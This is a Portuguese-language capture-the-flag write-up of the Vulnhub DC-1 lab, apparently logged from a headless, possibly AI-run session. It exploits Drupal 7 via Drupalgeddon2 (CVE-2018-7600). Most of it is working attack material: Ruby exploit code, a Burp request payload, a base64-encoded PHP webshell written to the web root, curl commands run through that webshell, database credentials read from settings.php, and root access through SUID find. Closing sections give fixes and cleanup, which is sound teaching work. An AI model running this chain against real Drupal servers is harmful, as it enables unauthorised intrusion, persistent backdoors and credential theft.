$clean_url = "?q=" if not (response.code == "200" and not response.body.empty?)

elementsv8 = ["mail", "timezone"]
elementsv7 = ["name"]
elements = $drupalverion.start_with?("8") ? elementsv8 : elementsv7

# ★ Prova de execução: pede ao alvo para ecoar uma string aleatória de 8
#   letras. Se a string voltar na resposta, o comando realmente rodou no
#   servidor — essa é a confirmação real do vetor, não um número de versão.
elements.each do|e|
  $element = e
  random = (0...8).map { (65 + rand(26)).chr }.join
  url, payload = gen_evil_url("echo #{random}", e)
  response = http_request(url, "post", payload, $session_cookie)
  if (response.code == "200" or response.code == "500") and not response.body.empty?
    result = clean_result(response.body)
    break if response.body.match(/#{random}/)
  else
    exit
  end
end

# ★ Grava a webshell persistente na raiz web (e em dois caminhos
#   alternativos, caso o primeiro não seja gravável), usando o mesmo
#   #post_render para rodar um "tee" no sistema de arquivos do alvo.
webshellpath = ""
paths = ["", "sites/default/", "sites/default/files/"]
paths.each do|path|
  folder = path.empty? ? "./" : path
  webshellpath = "#{path}#{webshell}"
  cmd = "#{bashcmd} | tee #{webshellpath}"
  cmd = "mv -f #{path}.htaccess #{path}.htaccess-bak; #{cmd}" if path == "sites/default/files/"
  url, payload = gen_evil_url(cmd, $element)
  response = http_request(url, "post", payload, $session_cookie)
  if response.code == "200" and not response.body.empty?
    response = http_request("#{$target}#{webshellpath}", "post", "c=hostname", $session_cookie)
    break if response.code == "200" and not response.body.empty?
  end
  webshellpath = ""
end if try_phpshell

# --- a partir daqui o script entra num loop interativo via Readline,
#     enviando cada comando digitado como "c=<comando>" para a webshell
#     recém-gravada (ver Fase 5 sobre por que não usamos esse loop) ---
```

**Tabela do que cada trecho relevante faz:**

| Trecho | Requisição HTTP montada | Payload | Condição de sucesso |
|---|---|---|---|
| Detecção de versão | `GET` em `CHANGELOG.txt`, `includes/bootstrap.inc`, raiz | nenhum (leitura) | `X-Generator` ou meta tag `Generator` presente, ou `403` em caminho específico de versão |
| Teste do formulário | `GET /user/password` (ou `?q=user/password` se URLs limpas desabilitadas) | nenhum | `200` com corpo não vazio |
| Prova de execução | `POST` em `user/password` com `name[#post_render][]=exec&name[#markup]=echo <random>` | comando `echo <string aleatória>` | resposta contém a string aleatória |
| Gravação da webshell | mesmo mecanismo, comando = `echo <base64 do PHP> \| base64 -d \| tee shell.php` | grava `shell.php` na raiz | requisição a `shell.php?c=hostname` retorna `200` |

---

## Fase 5 — Execução e confirmação de RCE

### Etapa 5.1 — Rodar o exploit

🖥️ **Na interface (jeito simples):** abrir um terminal no Kali e rodar o comando abaixo interativamente — depois de "RCE confirmada", o próprio script abre um prompt (`DC-1>>`) onde se digita comandos normalmente, um de cada vez, até digitar `exit`.

🤖 **Como eu fiz (headless, sem terminal interativo):** como esta sessão não tem um TTY interativo, os comandos de teste (`id`, `whoami`) e o `exit` final foram entregues via `stdin` com `printf`, em vez de digitados manualmente no prompt do exploit:

```bash
printf 'id\nwhoami\nexit\n' | ruby /tmp/drupalgeddon2.rb http://192.168.155.193/
```

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `printf 'id\nwhoami\nexit\n'` | gera as linhas que o loop `Readline.readline` do script vai ler | substitui a digitação manual, mantendo o comando reproduzível |
| `ruby /tmp/drupalgeddon2.rb` | interpreta e roda o exploit Ruby | nenhuma flag de linha de comando própria é necessária |
| `http://192.168.155.193/` | único argumento posicional (`ARGV[0]`) | é o `$target` usado em toda a lógica do script — nenhuma edição de código foi necessária |

**Saída obtida (íntegra):**

```text
--==[::#Drupalggedon2::]==--
--------------------------------------------------------------------------------
[i] Target : http://192.168.155.193/
--------------------------------------------------------------------------------
[!] MISSING: http://192.168.155.193/CHANGELOG.txt    (HTTP Response: 404)
[!] MISSING: http://192.168.155.193/core/CHANGELOG.txt    (HTTP Response: 404)
[+] Found  : http://192.168.155.193/includes/bootstrap.inc    (HTTP Response: 403)
[!] MISSING: http://192.168.155.193/core/includes/bootstrap.inc    (HTTP Response: 404)
[+] Found  : http://192.168.155.193/includes/database.inc    (HTTP Response: 403)
[+] URL    : v7.x/6.x?
[+] Found  : http://192.168.155.193/    (HTTP Response: 200)
[+] Metatag: v7.x/6.x [Generator]
[!] MISSING: http://192.168.155.193/    (HTTP Response: 200)
[+] Drupal?: v7.x/6.x
--------------------------------------------------------------------------------
[*] Testing: Form   (user/password)
[+] Result : Form valid
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - -
[*] Testing: Clean URLs
[+] Result : Clean URLs enabled
--------------------------------------------------------------------------------
[*] Testing: Code Execution   (Method: name)
[i] Payload: echo LUXEGZPN
[+] Result : LUXEGZPN
[+] Good News Everyone! Target seems to be exploitable (Code execution)! w00hooOO!
--------------------------------------------------------------------------------
[*] Testing: Existing file   (http://192.168.155.193/shell.php)
[i] Response: HTTP 404 // Size: 13
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - -
[*] Testing: Writing To Web Root   (./)
[i] Payload: echo PD9waHAgaWYoIGlzc2V0KCAkX1JFUVVFU1RbJ2MnXSApICkgeyBzeXN0ZW0oICRfUkVRVUVTVFsnYyddIC4gJyAyPiYxJyApOyB9 | base64 -d | tee shell.php
[+] Result : <?php if( isset( $_REQUEST['c'] ) ) { system( $_REQUEST['c'] . ' 2>&1' ); }
[+] Very Good News Everyone! Wrote to the web root! Waayheeeey!!!
--------------------------------------------------------------------------------
[i] Fake PHP shell:   curl 'http://192.168.155.193/shell.php' -d 'c=hostname'
DC-1>> id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
DC-1>> whoami
www-data
DC-1>> exit
```

**O que observar, em ordem:**

1. `MISSING: CHANGELOG.txt (404)` confirma, pelo próprio exploit, o que já havíamos encontrado manualmente na Fase 2 — não foi um erro nosso;
2. `Metatag: v7.x/6.x [Generator]` — o script conseguiu ler a meta tag `Generator` da própria home (`response.code == 200`), reduzindo a incerteza para "7.x ou 6.x" (o Nmap já havia eliminado a ambiguidade a favor de 7);
3. `Testing: Code Execution` com payload `echo LUXEGZPN` e resultado `LUXEGZPN` — **essa é a prova real de RCE**: string aleatória gerada pelo próprio script, ecoada de volta pelo servidor;
4. `Wrote to the web root!` — a webshell `shell.php` foi gravada com sucesso na raiz pública;
5. o prompt mudou de "não identificado" para `DC-1>>` — esse valor vem do próprio comando `hostname` executado no alvo (usado pelo script para compor o prompt), revelando que o hostname real da máquina é **DC-1**;
6. `id`/`whoami` dentro do prompt confirmam `uid=33(www-data)`.

**Decisão:** RCE confirmada, webshell persistente disponível em `http://192.168.155.193/shell.php`. O loop interativo do script (baseado em `Readline`) não é confortável para automação — a partir daqui, a pós-exploração usa `curl` direto contra `shell.php`, mais simples de repetir e sem depender de um terminal interativo (ver Troubleshooting).

---

## Fase 6 — Pós-exploração via webshell

> Todos os comandos desta fase são **payloads executados no alvo** através da webshell HTTP — nunca comandos locais do Kali.

### Etapa 6.1 — Identidade, hostname e busca imediata pela flag

**Objetivo:** confirmar identidade e, imediatamente depois (antes de qualquer outra enumeração), procurar a flag de usuário — regra fixa deste vault: a busca pela flag é sempre o segundo passo após ganhar shell.

```bash
curl -s http://192.168.155.193/shell.php -d "c=id; whoami; hostname"
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-d "c=..."` | envia os comandos no corpo como `POST`, no parâmetro `c` que a webshell espera (`$_REQUEST['c']` aceita GET ou POST) | reproduz exatamente a interface `curl ... -d 'c=hostname'` que o próprio exploit sugeriu na Fase 5 |
| `id; whoami; hostname` | três comandos encadeados com `;` (executa cada um independente do resultado do anterior) | uma única requisição HTTP em vez de três |

**Saída obtida:**

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data
DC-1
```

```bash
curl -s http://192.168.155.193/shell.php --data-urlencode "c=find / -iname 'local.txt' -o -iname 'user.txt' -o -iname 'flag*.txt' -o -iname 'proof.txt' 2>/dev/null"
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `--data-urlencode` | codifica corretamente aspas e espaços do comando `find` dentro do corpo HTTP | o comando `find` usa aspas simples e operadores `-o`, que quebrariam se enviados sem escapar |
| `find / -iname ... -o -iname ...` | busca por qualquer um dos nomes de flag conhecidos, ignorando maiúsculas/minúsculas | cobre as duas convenções de nome vistas em labs diferentes (`user.txt`/`local.txt`, `root.txt`/`proof.txt`) |
| `2>/dev/null` | descarta mensagens de "Permission denied" | mantém a saída limpa, sem afetar os resultados válidos |

**Saída obtida:**

```text
/home/flag4/flag4.txt
/home/local.txt
/var/www/flag1.txt
/root/proof.txt
```

**O que observar:** quatro arquivos candidatos — padrão clássico da máquina Vulnhub **DC-1**, que usa múltiplas flags "de pista" (texto explicativo) misturadas com as flags reais (hash). Por isso o próximo passo é ler o **conteúdo** de cada uma, nunca confiar só no nome.

### Etapa 6.2 — Lendo cada candidato

```bash
curl -s http://192.168.155.193/shell.php --data-urlencode "c=cat /var/www/flag1.txt 2>&1"
curl -s http://192.168.155.193/shell.php --data-urlencode "c=cat /home/flag4/flag4.txt 2>&1"
curl -s http://192.168.155.193/shell.php --data-urlencode "c=cat /home/local.txt 2>&1"
curl -s http://192.168.155.193/shell.php --data-urlencode "c=cat /root/proof.txt 2>&1"
```

**Saída obtida, arquivo por arquivo:**

```text
=== /var/www/flag1.txt ===
Every good CMS needs a config file - and so do you.

=== /home/flag4/flag4.txt ===
Can you use this same method to find or access the flag in root?

Probably. But perhaps it's not that easy.  Or maybe it is?

=== /home/local.txt ===
efbe92c1a01cb2186a68ee0cac77b4fe

=== /root/proof.txt ===
cat: /root/proof.txt: Permission denied
```

**O que observar:**

- `flag1.txt` e `flag4.txt` **não são flags de verdade** — são pistas textuais plantadas pelo autor da máquina. `flag1` aponta explicitamente para "arquivo de configuração" (o `settings.php` do Drupal); `flag4` antecipa a técnica de privesc (usar `find` para "achar/acessar" algo em root);
- `local.txt` **é** a flag real de usuário: `efbe92c1a01cb2186a68ee0cac77b4fe`;
- `proof.txt` existe, mas nega leitura como `www-data` — confirma que é a flag de root, ainda inacessível.

**Decisão:** seguir a pista de `flag1.txt` e checar o arquivo de configuração do Drupal antes de ir para escalação de privilégio.

### Etapa 6.3 — Seguindo a pista: credenciais no `settings.php`

```bash
curl -s http://192.168.155.193/shell.php --data-urlencode 'c=grep -A20 "databases" /var/www/sites/default/settings.php'
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `grep -A20 "databases"` | imprime a linha que contém `databases` e as 20 seguintes | o bloco de configuração de banco do Drupal é um array PHP multilinha; 20 linhas cobre o bloco inteiro sem baixar o arquivo todo |
| `/var/www/sites/default/settings.php` | caminho convencional do Drupal 7 para configuração do site padrão | conhecimento prévio do framework — quem não conhece chegaria aqui enumerando `/var/www/sites/` recursivamente após ver a dica do `flag1.txt` |

**Saída obtida:**

```text
$databases = array (
  'default' =>
  array (
    'default' =>
    array (
      'database' => 'drupaldb',
      'username' => 'dbuser',
      'password' => 'R0ck3t',
      'host' => 'localhost',
      'port' => '',
      'driver' => 'mysql',
      'prefix' => '',
    ),
  ),
);
```

**O que observar:** credencial de banco `dbuser:R0ck3t`. Na máquina DC-1 original, esse par normalmente leva a uma segunda trilha (logar no MySQL, achar o hash do usuário admin do Drupal na tabela `users`, quebrá-lo, logar no painel e achar outra flag). **Essa trilha não foi seguida nesta sessão** — o objetivo declarado do laboratório era especificamente RCE via Drupalgeddon2 + privesc via SUID `find`, e o caminho direto (ver próxima fase) já chega em root sem precisar da credencial de banco. Documentada aqui como evidência real, não como parte do caminho vencedor.

### Etapa 6.4 — Enumeração de usuários e sudo

```bash
curl -s http://192.168.155.193/shell.php --data-urlencode 'c=cat /etc/passwd | grep -v nologin | grep -v false'
curl -s http://192.168.155.193/shell.php --data-urlencode 'c=sudo -l 2>&1'
```

**Saída obtida:**

```text
root:x:0:0:root:/root:/bin/bash
...
www-data:x:33:33:www-data:/var/www:/bin/sh
...
flag4:x:1001:1001:Flag4,,,:/home/flag4:/bin/bash

sh: 1: sudo: not found
```

**O que observar:** `sudo` **não está instalado** no alvo — a checagem retornou um erro de shell (`command not found`), não uma negação de permissão. Isso não é uma falha da nossa enumeração: significa que essa via de privesc simplesmente não existe aqui, e o próximo item do checklist (SUID) deve ser verificado diretamente.

---

## Fase 7 — Escalação de privilégio via SUID find

### Etapa 7.1 — Varredura de binários SUID

**Objetivo:** com `sudo` fora de cogitação, `find -perm -4000` é o próximo item do checklist padrão — localiza todo binário com o bit SUID ativo.

```bash
curl -s http://192.168.155.193/shell.php --data-urlencode 'c=find / -perm -4000 -type f 2>/dev/null'
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-perm -4000` | filtra arquivos cujo modo de permissão inclui o bit SUID (`4000` em octal) | é exatamente o bit que causa a herança de privilégio explicada nos Conceitos |
| `-type f` | limita a arquivos regulares | evita falsos positivos em outros tipos de entrada |
| `2>/dev/null` | descarta erros de permissão durante a varredura | `/proc` muda constantemente durante o scan (processos abrindo/fechando descritores), gerando ruído inofensivo — ver Troubleshooting |

**Saída obtida:**

```text
/bin/mount
/bin/ping
/bin/su
/bin/ping6
/bin/umount
/usr/bin/at
/usr/bin/chsh
/usr/bin/passwd
/usr/bin/newgrp
/usr/bin/chfn
/usr/bin/gpasswd
/usr/bin/procmail
/usr/bin/find
/usr/sbin/exim4
/usr/lib/pt_chown
/usr/lib/openssh/ssh-keysign
/usr/lib/eject/dmcrypt-get-device
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/sbin/mount.nfs
```

**O que observar:** a maioria da lista é SUID **esperado** (`passwd`, `su`, `mount` — binários que legitimamente precisam de privilégio elevado para uma ação específica e controlada). `/usr/bin/find`, porém, **não deveria** ter SUID em nenhum cenário normal — é um utilitário de busca de propósito geral, sem motivo de design para rodar como root. Esse é o vetor de privesc deste laboratório, confirmado no [GTFOBins](https://gtfobins.github.io/gtfobins/find/#suid).

### Etapa 7.2 — Confirmando a escalação com `id`

**Objetivo:** antes de tentar ler qualquer arquivo restrito, confirmar que o mecanismo realmente eleva o `euid` — testar com um arquivo inofensivo (`/etc/passwd`, legível por qualquer usuário) evita qualquer risco de erro silencioso.

```bash
curl -s http://192.168.155.193/shell.php --data-urlencode 'c=find /etc/passwd -exec id \; -quit'
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `/etc/passwd` | arquivo-alvo que o `find` vai "encontrar" | qualquer caminho existente serve — o objetivo não é o arquivo em si, é disparar o `-exec` |
| `-exec id \;` | executa `id` para cada resultado encontrado | `id` imprime `euid` explicitamente, útil para confirmar a técnica sem side effects |
| `-quit` | encerra o `find` após o primeiro resultado | evita repetir a execução (aqui, só há um arquivo correspondente, mas é boa prática) |
| `\;` (barra invertida antes do `;`) | escapa o `;` para o shell do `find`, não do bash que está montando o comando `curl` | sem o escape, o `;` encerraria o comando bash antes de chegar ao `find` |

**Saída obtida:**

```text
uid=33(www-data) gid=33(www-data) euid=0(root) groups=0(root),33(www-data)
```

**O que observar:** exatamente o mecanismo descrito nos Conceitos fundamentais — `uid=33` (identidade real, quem chamou o `find`) mas **`euid=0(root)`** (identidade efetiva, herdada do dono do binário `find`, que tem SUID). É essa segunda identidade que o kernel usa para checar permissão de arquivo.

**Decisão:** escalação confirmada de forma segura, sem tocar em nenhum arquivo sensível ainda. Próximo passo: usar a mesma técnica para ler a flag de root.

---

## Fase 8 — Captura das flags

### Etapa 8.1 — Lendo `/root/proof.txt` como root

```bash
curl -s http://192.168.155.193/shell.php --data-urlencode 'c=find /root/proof.txt -exec cat /root/proof.txt \; -quit'
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `/root/proof.txt` (como argumento de busca) | restringe o `find` a esse único arquivo | evita percorrer todo o `/root`, já sabemos o caminho exato desde a Etapa 6.1 |
| `-exec cat /root/proof.txt \;` | executa `cat` sobre o mesmo arquivo, agora com `euid=0` | a Etapa 7.2 já provou que esse `cat` roda com privilégio de root |

**Saída obtida:**

```text
a6992438b3994d9f95c1a691163eb2f1
```

**O que observar:** desta vez `cat /root/proof.txt` funcionou — na Etapa 6.2, o mesmo comando (sem passar pelo `find` SUID) tinha retornado `Permission denied`, porque rodava com `euid=33`. A única diferença entre as duas tentativas é o mecanismo de elevação.

### Etapa 8.2 — Confirmando o fim da cadeia (`thefinalflag.txt`)

```bash
curl -s http://192.168.155.193/shell.php --data-urlencode 'c=find /root -exec ls -la /root \; -quit'
curl -s http://192.168.155.193/shell.php --data-urlencode 'c=find /root/thefinalflag.txt -exec cat /root/thefinalflag.txt \; -quit'
```

**Saída obtida:**

```text
total 36
drwx------  4 root root 4096 Aug  3 04:05 .
drwxr-xr-x 23 root root 4096 Feb 19  2019 ..
drwx------  2 root root 4096 Mar 29  2022 .aptitude
-rw-------  1 root root    6 Mar 30  2022 .bash_history
-rw-r--r--  1 root root  949 Feb 19  2019 .bashrc
drwxr-xr-x  3 root root 4096 Feb 19  2019 .drush
-rw-r--r--  1 root root  140 Nov 20  2007 .profile
-rw-r--r--  1 root root   33 Aug  3 04:05 proof.txt
-rw-r--r--  1 root root  173 Feb 19  2019 thefinalflag.txt

Well done!!!!

Hopefully you've enjoyed this and learned some new skills.

You can let me know what you thought of this little journey
by contacting me via Twitter - @DCAU7
```

**O que observar:** `thefinalflag.txt` é a mensagem de encerramento característica da máquina Vulnhub **DC-1** — confirma de forma independente (junto com o hostname `DC-1` visto na Fase 5) que este é o mesmo laboratório clássico, aqui reempacotado com IP próprio.

**Flags finais:**

| Flag | Valor | Caminho |
|---|---|---|
| Usuário | `efbe92c1a01cb2186a68ee0cac77b4fe` | `/home/local.txt` |
| Root | `a6992438b3994d9f95c1a691163eb2f1` | `/root/proof.txt` |

---

## Alternativa visual com Burp Suite

> **Não executado nesta máquina — alternativa didática.** Toda a exploração usou `curl`/Ruby headless; o fluxo abaixo descreve como reproduzir manualmente o mesmo request no Burp, sem nenhuma saída fabricada.

1. Configurar o Firefox para usar o proxy do Burp (`127.0.0.1:8080`) e navegar até `http://192.168.155.193/?q=user/password`.
2. Em **Proxy → HTTP history**, localizar o `GET` para `user/password` e enviar para o **Repeater** (`Ctrl+R`).
3. Trocar o método para `POST` e, no corpo, substituir o par `name=<qualquer valor>` normal por:
   ```
   form_id=user_pass&name[%23post_render][]=exec&name[%23type]=markup&name[%23markup]=echo TESTE123
   ```
4. Enviar e conferir, na aba **Response**, se o corpo contém `input type="hidden" name="form_build_id" value="..."` — esse valor precisa ser extraído e reenviado num segundo request para `file/ajax/name/%23value/<form_build_id>` (o AJAX callback que o Ruby automatiza na função `gen_evil_url`).
5. Se a segunda resposta contiver `TESTE123`, o Repeater confirma a mesma RCE que o exploit automatizado provou na Fase 5 — só que passo a passo, visível em cada aba do Burp (**Params**, **Headers**, **Response**).

Esse fluxo é útil para depurar manualmente quando um exploit público falha silenciosamente: ver exatamente qual campo/valor está sendo rejeitado, em vez de confiar só na saída resumida do script.

---

## Limpeza do laboratório

| Artefato | Caminho no alvo | Como remover |
|---|---|---|
| Webshell PHP | `/var/www/shell.php` (raiz do Drupal) | `rm /var/www/shell.php` (via a própria webshell, antes de removê-la: `curl ... --data-urlencode 'c=rm /var/www/shell.php'`) |

Nenhum outro arquivo foi criado ou modificado no alvo — a escalação via `find` não grava nada em disco, apenas herda `euid=0` durante a execução do `-exec`.

---

## Troubleshooting

Friction real desta sessão, na ordem em que aconteceu:

1. **`CHANGELOG.txt` ausente não significa vetor inexistente.** O arquivo de fingerprint padrão do Drupal foi removido (404 em todas as variações de caixa testadas), e o `README.txt` alternativo não trouxe versão. Em vez de insistir em mais arquivos ou partir direto para feroxbuster, a decisão foi confiar na prova empírica de execução de código que o próprio exploit já implementa (payload de eco com string aleatória) — mais confiável do que qualquer fingerprint de arquivo estático.
2. **Nem todo PoC do mesmo CVE ataca o mesmo endpoint.** `44448.py` e `44449.rb` compartilham o CVE-2018-7600, mas `44448.py` está hardcoded para o vetor de Drupal 8.x (`user/register`, campo `mail`). Ler o código antes de rodar evitou gastar uma tentativa contra o formulário errado.
3. **Dependência de gem ausente falha silenciosamente na primeira linha do `require`.** Sem a gem `highline` instalada, o script Ruby não chegaria nem a tentar a conexão HTTP — um erro fácil de confundir com "o alvo não é vulnerável" se não se olhar a mensagem de erro do interpretador com atenção.
4. **Loop interativo (`Readline`) não é ideal para automação headless.** Rodar o exploit com `printf 'id\nwhoami\nexit\n' | ruby ...` funciona, mas a saída vem cheia de sequências de escape ANSI (cores/cursor) que sujam a leitura programática. Assim que a webshell `shell.php` foi confirmada gravada, a pós-exploração inteira passou a usar `curl` puro contra ela — mesmo canal, saída limpa, sem depender de terminal interativo (mesmo princípio de "shell não-interativo → usar webshell direto" já aplicado em outras máquinas deste vault).
5. **Ruído de `find /perm -4000` no `/proc` não é erro real.** A varredura completa gera mensagens como `find: '/proc/<pid>/fd/5': No such file or directory` — o processo cujo PID foi listado terminou ou fechou aquele descritor entre o `find` listar o diretório e tentar abri-lo (condição de corrida inofensiva, comum em qualquer varredura de `/proc`). `2>/dev/null` filtra esse ruído sem esconder erros relevantes de outras partes da árvore.

---

## Causa-raiz e correções

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| RCE pré-autenticação (CVE-2018-7600 / SA-CORE-2018-002) | A Form API do Drupal 7/8 não validava que campos esperados como string simples (`name` em `user/password`, `mail` em `user/register`) não podiam receber um array com chaves de controle internas (`#post_render`, `#markup`) vindas diretamente da entrada do usuário | Atualizar para Drupal ≥ 7.58 / ≥ 8.5.1 (a correção oficial da SA-CORE-2018-002 adicionou checagem de tipo antes de processar essas chaves); em produção, aplicar patches de segurança do core assim que publicados, sem esperar por um ciclo de manutenção maior |
| Fuga de credencial de banco em `settings.php` | Credenciais de banco em texto plano no arquivo de configuração, legível por qualquer processo com o mesmo `euid` do servidor web (aqui, alcançável via RCE) | Restringir permissões do arquivo (`chmod 640`, dono `root:www-data`), usar variáveis de ambiente/secret manager em vez de credenciais em texto plano quando possível, e nunca reutilizar a senha de banco em outras contas do sistema |
| SUID indevido em `/usr/bin/find` | Bit SUID aplicado a um binário utilitário genérico sem necessidade de privilégio elevado — provavelmente configuração incorreta/de propósito didático, não uma necessidade real de nenhum software instalado | Remover o bit: `chmod u-s /usr/bin/find`; auditar periodicamente `find / -perm -4000` em produção e justificar cada binário SUID encontrado; se elevação for genuinamente necessária, usar `sudo` com regra específica (`NOPASSWD` restrito a um comando exato) em vez de SUID genérico |

---

## Checklist de replicação

- [ ] Ler `http-generator`/`http-title` do próprio `nmap -sC` antes de rodar qualquer ferramenta de fingerprint adicional — muitas vezes já revela CMS + major version
- [ ] Tentar `CHANGELOG.txt`/`README.txt` (e variações de caixa) para a versão exata, mas não travar se ambos falharem
- [ ] Antes de rodar qualquer PoC de CVE, ler o código e confirmar contra qual endpoint/versão ele foi escrito — CVEs com múltiplos PoCs frequentemente cobrem vetores diferentes por versão
- [ ] Instalar dependências (`gem`/`pip`) de exploits baixados antes de descartar um PoC como "não funciona"
- [ ] Preferir uma webshell HTTP persistente a um loop interativo customizado quando o canal já é HTTP simples — mais fácil de automatizar e depurar
- [ ] Ler o **conteúdo** de todo candidato a flag encontrado via `find`, nunca confiar só no nome do arquivo — flags "isca" com texto explicativo são comuns
- [ ] `sudo -l` primeiro; se o binário nem existir no alvo, ir direto para a varredura de SUID
- [ ] Ao achar um binário SUID suspeito, testar com um comando inofensivo (`id` sobre um arquivo público) antes de tentar ler algo sensível — confirma o mecanismo sem risco
- [ ] Consultar o GTFOBins (https://gtfobins.github.io/) para a sintaxe exata de abuso de cada binário SUID/sudo encontrado

---

## Glossário

| Termo | Definição |
|---|---|
| **CMS** | Content Management System — sistema que gerencia conteúdo de um site sem exigir edição manual de código a cada publicação |
| **Drupal** | CMS open-source em PHP; organiza páginas e formulários internamente como *render arrays* |
| **Render array** | Estrutura de array PHP usada pelo Drupal para descrever como um elemento deve ser processado/exibido, com chaves especiais prefixadas por `#` |
| **Type confusion (confusão de tipos)** | Classe de vulnerabilidade em que um campo que deveria receber um tipo de dado (ex: string) recebe outro (ex: array), e o código downstream trata esse tipo inesperado como se fosse confiável |
| **RCE** | Remote Code Execution — capacidade de executar comandos arbitrários no servidor remoto |
| **SA-CORE-2018-002** | Identificador do aviso de segurança oficial do Drupal para esta vulnerabilidade (equivalente ao "boletim" da própria organização, complementar ao CVE) |
| **EDB-ID** | Identificador numérico de um exploit no Exploit-DB |
| **Webshell** | Arquivo (aqui, PHP) que recebe comandos via requisição HTTP e os executa no servidor |
| **SUID (Set User ID)** | Bit de permissão que faz um binário rodar com o UID efetivo do dono do arquivo, não do usuário que o executou |
| **UID real × UID efetivo (euid)** | UID real é quem iniciou o processo (não muda com SUID); UID efetivo é a identidade usada nas checagens de permissão de arquivo — é isso que o SUID substitui |
| **GTFOBins** | Catálogo (https://gtfobins.github.io/) de binários Unix que podem ser abusados para escalar privilégio quando combinados com sudo/SUID/capabilities |
| **NSE** | Nmap Scripting Engine — os scripts (`-sC`) que coletam informação adicional durante um scan Nmap |
| **rpcbind** | Serviço Linux que mapeia números de programa RPC para portas TCP/UDP dinâmicas (portas 111 e a porta "status" associada, como a 41720 vista aqui) |

---

## Cadeia de exploração resumida

```text
nmap (80/tcp, http-generator: Drupal 7)
    → CHANGELOG.txt removido / README.txt sem versão → confirmação via prova de RCE do próprio exploit
    → searchsploit drupal → 44448.py (vetor Drupal 8, descartado) / 44449.rb (auto-detecta, escolhido)
    → gem install highline (dependência ausente)
    → Drupalgeddon2 (CVE-2018-7600): POST user/password, name[#post_render][]=exec
    → shell.php gravado na raiz web → RCE confirmada (echo <random>)
    → curl shell.php -d "c=..." → www-data @ DC-1
    → find / flag* → flag1 (pista) → settings.php → dbuser:R0ck3t (trilha não seguida)
    → /home/local.txt → flag de usuário
    → sudo -l (não instalado) → find / -perm -4000 → /usr/bin/find (SUID)
    → find /etc/passwd -exec id \; -quit → euid=0(root) confirmado (GTFOBins)
    → find /root/proof.txt -exec cat ... → flag de root
```
